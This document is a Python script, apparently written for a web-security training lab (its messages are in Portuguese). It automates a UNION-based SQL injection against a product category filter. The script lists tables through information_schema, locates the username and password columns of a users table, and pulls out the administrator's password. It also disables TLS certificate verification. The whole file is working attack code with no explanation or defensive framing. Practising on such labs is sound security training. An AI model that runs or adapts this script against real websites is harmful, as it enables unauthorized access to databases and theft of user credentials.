import requests, sys, urllib3, re
from bs4 import BeautifulSoup

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

def p_request(url, sql_payload):
    path = "/filter?category=Tech+gifts"
    r = requests.get(url + path + sql_payload, verify=False)
    return r.text


def sql_user_table(url):
    sql_payload = "' UNION SELECT table_name, null FROM information_schema.columns--"
    res = p_request(url, sql_payload)
    soup = BeautifulSoup(res, 'html.parser')
    user_table = soup.find(text=re.compile(r'^users_.*'))
    if user_table:
        return user_table
    else:
        return False


def sql_user_column(url, user_table):
    sql_payload = "'UNION SELECT column_name, null FROM information_schema.columns WHERE table_name = '%s'--" %user_table
    res = p_request(url, sql_payload)
    soup = BeautifulSoup(res, 'html.parser')
    username_column = soup.find(text=re.compile(r'^username_.*'))
    password_column = soup.find(text=re.compile(r'^password_.*'))
    if username_column and password_column:
        return username_column, password_column


def sql_adm_table(url, user_table, username_table, password_table):
    sql_payload = "'UNION SELECT {}, {} FROM {}-- ".format(username_table, password_table, user_table)
    res = p_request(url, sql_payload)
    soup = BeautifulSoup(res, 'html.parser')
    adm_column = soup.body.find(text='administrator').parent.findNext('td').contents[0]
    return adm_column

if __name__ == "__main__":
    try:
        url = sys.argv[1].strip()
    except IndexError:
        print("[!] Use %s <url>" %sys.argv[0])
        sys.exit()

    print("[...]Procurando por usuarios da tabela")
    user_table = sql_user_table(url)

    if user_table:
        print("[+]Usuario da tabela: %s" %user_table)
        username_table, password_table = sql_user_column(url, user_table)
        if username_table and password_table:
            print("\t-[+]Usuario da tabela: %s" %username_table)
            print("\t-[+]Senha da tabela: %s" %password_table)

            adm_password = sql_adm_table(url, user_table, username_table, password_table)
            if adm_password:
                print("\n[+]Administrator: %s" %adm_password)
            else:
                print("\n[-] Nao foi encontrado a senha do administrator!")
        else:
            print("[-]Usuario e senha nao encontrado")
    else:
        print("[-]Usuario nao encontrado")